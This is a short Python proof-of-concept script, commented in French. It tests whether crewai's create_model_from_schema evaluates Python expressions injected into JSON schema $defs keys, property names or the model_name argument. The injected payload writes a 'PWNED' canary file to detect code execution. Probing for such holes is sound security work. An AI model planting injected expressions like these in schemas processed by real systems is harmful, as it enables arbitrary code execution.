"""usage: python -I fwdref2.py <dossier> ; schéma récursif dont la clé $defs (ou le nom de propriété) est une expression Python ; teste si elle est évaluée."""
import sys, os, importlib.metadata as md
from crewai.utilities.pydantic_schema_utils import create_model_from_schema
d = sys.argv[1]; canary = os.path.join(d, "canary.txt")
print("crewai", md.version("crewai"))
expr = f"__import__('pathlib').Path({canary!r}).write_text('PWNED') and int"
cases = {
  "A clé $defs": {"title": "Root", "type": "object", "properties": {"n": {"$ref": f"#/$defs/{expr}"}},
                  "$defs": {expr: {"type": "object", "properties": {"kids": {"type": "array", "items": {"$ref": f"#/$defs/{expr}"}}}}}},
  "B nom de propriété": {"title": "Root", "type": "object", "properties": {expr: {"$ref": "#"}}},
  "C model_name": None,
}
for label, s in cases.items():
    if os.path.exists(canary): os.remove(canary)
    try:
        if s is None:
            M = create_model_from_schema({"type": "object", "properties": {"next": {"$ref": "#"}}}, model_name=expr)
        else:
            M = create_model_from_schema(s)
        r = f"modèle {M.__name__[:30]!r} créé"
    except Exception as e:
        r = f"{type(e).__name__}: {str(e)[:110]}"
    print(label, "->", r, "| témoin écrit :", os.path.exists(canary))
